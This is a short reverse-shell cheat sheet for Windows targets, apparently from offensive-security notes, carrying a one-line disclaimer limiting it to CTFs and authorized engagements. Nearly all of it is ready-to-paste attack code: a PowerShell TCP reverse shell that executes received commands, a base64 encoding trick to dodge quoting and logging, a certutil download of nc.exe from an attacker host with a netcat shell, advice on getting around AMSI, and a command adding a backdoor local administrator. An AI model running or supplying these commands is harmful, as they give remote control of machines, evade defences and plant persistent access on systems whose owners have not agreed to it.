# PowerShell Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

The default for Windows targets. Keep the plain version for quick paste and the base64 version for when quoting or basic logging gets in the way.

## Usage
Fill in your IP and port, then run the plain one-liner in a PowerShell session on the target.

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

## Base64 variant
PowerShell expects UTF-16LE before base64, so encode the script on your Linux box like this.

```bash
echo -n '<paste the one-liner from above>' | iconv -t UTF-16LE | base64 -w0
```

Run the output on the target.

```powershell
powershell -nop -e <BASE64_HERE>
```

## Dropping a binary instead
If AMSI blocks the one-liner, stage `nc.exe` with certutil and shell out with that.

```cmd
certutil -urlcache -split -f http://IP:PORT/nc.exe nc.exe
nc.exe IP PORT -e cmd.exe
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Windows shells do not take the Python TTY trick. If you need a stable interactive session, catch the callback with Meterpreter or move to an evil-winrm or RDP foothold once you have creds.

## Injection variant (privilege escalation)

When a `.ps1` scheduled task, logon script, or profile runs with admin rights, add an account rather than reaching for a TTY trick, since Windows has none.

Add a local admin when the script runs elevated:

```powershell
net user h Pass123! /add; net localgroup administrators h /add
```

Reverse shell one-liner:

```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('IP',PORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```
